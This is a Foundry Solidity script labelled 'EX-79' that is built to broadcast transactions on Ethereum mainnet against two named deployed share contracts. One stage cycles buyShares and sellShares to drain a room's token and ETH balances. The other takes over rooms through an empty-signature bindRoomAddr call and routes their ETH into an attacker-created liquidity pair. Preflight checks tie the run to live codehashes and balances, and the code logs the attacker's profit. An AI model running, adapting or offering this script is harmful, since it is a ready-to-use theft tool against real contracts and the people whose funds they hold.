// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import {AttackToken} from "../src/AttackToken.sol";

interface IOldSharesX {
    function getBuyPriceAfterFee(uint256 sharesSubject, uint256 amount) external view returns (uint256);
    function sharesSupply(uint256) external view returns (uint256);
    function roomEthBalance(uint256) external view returns (uint256);
    function sharesPool(uint256) external view returns (uint256);
    function paused() external view returns (bool);
    function buyShares(uint256 sharesSubject, uint256 amount) external payable;
    function sellShares(uint256 sharesSubject, uint256 amount, uint24 swapFee) external payable;
}
interface IV2SharesX {
    function roomEthBalance(uint256) external view returns (uint256);
    function sharesPool(uint256) external view returns (uint256);
    function bindRoomAddr(uint256 sharesSubject, uint256 timestamp, bytes calldata signature) external payable returns (bool);
    function sellToken(uint256 sharesSubject, address tokenIn, address tokenOut, uint256 amountIn, uint24 swapFee, uint256 amountOutMin) external;
    function excuteBuySingle(uint256 sharesSubject, address tokenIn, address tokenOut, uint256 amountIn, uint24 swapFee, uint8 version, uint256 amountOutMin) external payable;
}
interface ISwapDataX {
    function getTokenPairBalance(uint256 sharesSubject, address tokenIn, address tokenOut) external view returns (uint256);
}
interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWETHX is IERC20X {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IUniV2FactoryX { function createPair(address tokenA, address tokenB) external returns (address pair); }
interface IUniV2PairX is IERC20X { function mint(address to) external returns (uint256 liquidity); function burn(address to) external returns (uint256 amount0, uint256 amount1); }

/// @title EX-79 guarded T2T2 soul-shares extraction script (Ethereum mainnet chain id 1)
/// @notice Default is preflight/dry-run; actual broadcast ONLY via run.sh --broadcast with
///         CONFIRM_BROADCAST=YES_BROADCAST_EX79 and PRIVATE_KEY supplied locally.
/// Primary: 0x125016 room 7059689498325622784: buyShares(1) at token-ignorant curve price,
/// then sellShares(1, fee=3000) which liquidates pro-rata room PEPE/XEN/RLB/RNDR + room ETH.
/// The tx must come from an EOA (sharesCaller checks msg.sender == tx.origin); 2 txs per cycle.
/// Secondary (optional stage): 0x0aae empty-signature bindRoomAddr hijack of 2 MIKE rooms -> sellToken -> excuteBuySingle -> LP burn.
contract EX79T2T2 is Script {
    address constant A125 = 0x1250160faC87d0a238dcE5933Cde9543962c5a7b;
    address constant A0AAE = 0x0aae21537320170A70833ad5863cDA7772e9FcCB;
    address constant SW1 = 0xB650D70EE0F45F77b78D2620D093bcD4Ef1A9A6F;
    address constant SW2 = 0x0bBE0b9781143aC6761B26d0dD899F44422F9602;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant PEPE = 0x6982508145454Ce325dDbE47a25d4ec3d2311933;
    address constant XEN = 0x06450dEe7FD2Fb8E39061434BAbCFC05599a6Fb8;
    address constant RLB = 0x046EeE2cc3188071C02BfC1745A6b17c656e3f3d;
    address constant RNDR = 0x6De037ef9aD2725EB40118Bb1702EBb27e4Aeb24;
    address constant MIKE = 0x516B0a03A01d32E4AEAC8d692Bc2BD254BF7360B;
    address constant FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    uint256 constant OLD_ROOM = 7059689498325622784;
    uint256 constant A0_MIKE_1 = 7060906875327426560;
    uint256 constant A0_MIKE_2 = 7060916809100238848;
    bytes32 constant A125_CODEHASH = 0xc57b818078f280d9c72174ea64062e2e6e2655fa9388ffea24b301749f6bccaa;
    bytes32 constant A0AAE_CODEHASH = 0xf01cb2007e4bc103b771f497dc27b08d9b1c74c57ba8a5b71c26055d61f2d02e;

    function run() external {
        _preflight();
        bool preflightOnly = vm.envOr("EX79_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            _logState();
            console2.log("EX79 preflight-only OK (no transaction signed or sent)");
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory stage = vm.envOr("EX79_STAGE", string("primary"));
        uint256 maxBaseFee = vm.envOr("EX79_MAX_BASEFEE_WEI", uint256(500_000_000));
        require(block.basefee <= maxBaseFee, "EX79: basefee above guard");
        console2.log("EX79 sender", attacker);
        console2.log("EX79 block", block.number);
        console2.log("EX79 basefee wei", block.basefee);
        vm.startBroadcast(pk);
        if (keccak256(bytes(stage)) == keccak256(bytes("primary"))) {
            _primary(attacker);
        } else if (keccak256(bytes(stage)) == keccak256(bytes("secondary"))) {
            _secondary(attacker);
        } else {
            revert("EX79_STAGE must be primary or secondary");
        }
        vm.stopBroadcast();
    }

    function _preflight() internal view {
        require(block.chainid == 1, "EX79: chain-id must be 1");
        require(A125.code.length > 0 && A125.codehash == A125_CODEHASH, "EX79: 0x125016 codehash mismatch");
        require(A0AAE.code.length > 0 && A0AAE.codehash == A0AAE_CODEHASH, "EX79: 0x0aae codehash mismatch");
        require(!IOldSharesX(A125).paused(), "EX79: 0x125016 paused");
        require(IOldSharesX(A125).sharesSupply(OLD_ROOM) == 2, "EX79: target room supply changed");
        require(IOldSharesX(A125).roomEthBalance(OLD_ROOM) >= 15_000_000_000_000_000, "EX79: target room ETH changed");
        require(IOldSharesX(A125).getBuyPriceAfterFee(OLD_ROOM, 1) == 10_455_000_000_000_000, "EX79: buy price changed");
        require(ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, PEPE) >= 3_400_000e18, "EX79: PEPE room balance changed");
        require(ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, XEN) >= 200_000e18, "EX79: XEN room balance changed");
        require(ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, RLB) >= 8e18, "EX79: RLB room balance changed");
        require(ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, RNDR) >= 3e17, "EX79: RNDR room balance changed");
        require(IV2SharesX(A0AAE).roomEthBalance(A0_MIKE_1) == 0 && IV2SharesX(A0AAE).roomEthBalance(A0_MIKE_2) == 0, "EX79: 0x0aae room ETH non-zero");
    }

    function _logState() internal view {
        console2.log("chainid", block.chainid);
        console2.log("block", block.number);
        console2.log("basefee wei", block.basefee);
        console2.log("supply OLD_ROOM", IOldSharesX(A125).sharesSupply(OLD_ROOM));
        console2.log("buyPriceAfterFee(1)", IOldSharesX(A125).getBuyPriceAfterFee(OLD_ROOM, 1));
        console2.log("roomEthBalance", IOldSharesX(A125).roomEthBalance(OLD_ROOM));
        console2.log("PEPE pair balance", ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, PEPE));
        console2.log("XEN pair balance", ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, XEN));
        console2.log("RLB pair balance", ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, RLB));
        console2.log("RNDR pair balance", ISwapDataX(SW1).getTokenPairBalance(OLD_ROOM, WETH, RNDR));
        console2.log("0x0aae room1 sharesPool", IV2SharesX(A0AAE).sharesPool(A0_MIKE_1));
        console2.log("0x0aae MIKE pair1", ISwapDataX(SW2).getTokenPairBalance(A0_MIKE_1, MIKE, WETH));
        console2.log("0x0aae MIKE pair2", ISwapDataX(SW2).getTokenPairBalance(A0_MIKE_2, MIKE, WETH));
    }

    function _primary(address attacker) internal {
        uint256 cycles = vm.envOr("EX79_CYCLES", uint256(4));
        require(cycles >= 1 && cycles <= 4, "EX79: cycles must be 1..4 (cycle 5+ is net-negative)");
        uint24 fee = uint24(vm.envOr("EX79_SWAP_FEE", uint256(3000)));
        require(fee == 3000, "EX79: tested fee tier is 3000");
        for (uint256 i = 0; i < cycles; i++) {
            uint256 buyPrice = IOldSharesX(A125).getBuyPriceAfterFee(OLD_ROOM, 1);
            IOldSharesX(A125).buyShares{value: buyPrice}(OLD_ROOM, 1);
            require(IOldSharesX(A125).sharesSupply(OLD_ROOM) == 3, "EX79: supply not 3 after buy");
            IOldSharesX(A125).sellShares(OLD_ROOM, 1, fee);
            require(IOldSharesX(A125).sharesSupply(OLD_ROOM) == 2, "EX79: supply not restored to 2");
            console2.log("EX79 primary cycle", i + 1);
            console2.log("  buyPrice wei", buyPrice);
            console2.log("  attacker balance wei", attacker.balance);
        }
    }

    function _secondary(address attacker) internal {
        require(IV2SharesX(A0AAE).sharesPool(A0_MIKE_1) == 796_902_861_505_489, "EX79: 0x0aae sharesPool changed");
        uint256 bal1 = ISwapDataX(SW2).getTokenPairBalance(A0_MIKE_1, MIKE, WETH);
        uint256 bal2 = ISwapDataX(SW2).getTokenPairBalance(A0_MIKE_2, MIKE, WETH);
        require(bal1 > 0 && bal2 > 0, "EX79: MIKE balances zero");
        uint256 tokenSeed = vm.envOr("EX79_SECONDARY_TOKEN_SEED", uint256(1e24));
        uint256 wethSeed = vm.envOr("EX79_SECONDARY_WETH_SEED", uint256(0.01 ether));
        require(wethSeed > 0 && wethSeed <= 0.05 ether, "EX79: secondary seed out of guard range");
        AttackToken atk = new AttackToken();
        address pair = IUniV2FactoryX(FACTORY).createPair(address(atk), WETH);
        atk.mint(attacker, tokenSeed);
        atk.transfer(pair, tokenSeed);
        IWETHX(WETH).deposit{value: wethSeed}();
        IERC20X(WETH).transfer(pair, wethSeed);
        IUniV2PairX(pair).mint(attacker);
        IV2SharesX(A0AAE).bindRoomAddr(A0_MIKE_1, 0, hex"");
        IV2SharesX(A0AAE).sellToken(A0_MIKE_1, MIKE, WETH, bal1, 3000, 0);
        IV2SharesX(A0AAE).bindRoomAddr(A0_MIKE_2, 0, hex"");
        IV2SharesX(A0AAE).sellToken(A0_MIKE_2, MIKE, WETH, bal2, 3000, 0);
        uint256 re1 = IV2SharesX(A0AAE).roomEthBalance(A0_MIKE_1);
        uint256 re2 = IV2SharesX(A0AAE).roomEthBalance(A0_MIKE_2);
        IV2SharesX(A0AAE).excuteBuySingle(A0_MIKE_1, WETH, address(atk), re1, 3000, 2, 0);
        IV2SharesX(A0AAE).excuteBuySingle(A0_MIKE_2, WETH, address(atk), re2, 3000, 2, 0);
        uint256 lp = IERC20X(pair).balanceOf(attacker);
        IERC20X(pair).transfer(pair, lp);
        IUniV2PairX(pair).burn(attacker);
        uint256 wethBal = IERC20X(WETH).balanceOf(attacker);
        if (wethBal > 0) IWETHX(WETH).withdraw(wethBal);
        console2.log("EX79 secondary roomEth1 wei", re1);
        console2.log("EX79 secondary roomEth2 wei", re2);
        console2.log("EX79 secondary final ETH wei", attacker.balance);
    }
}
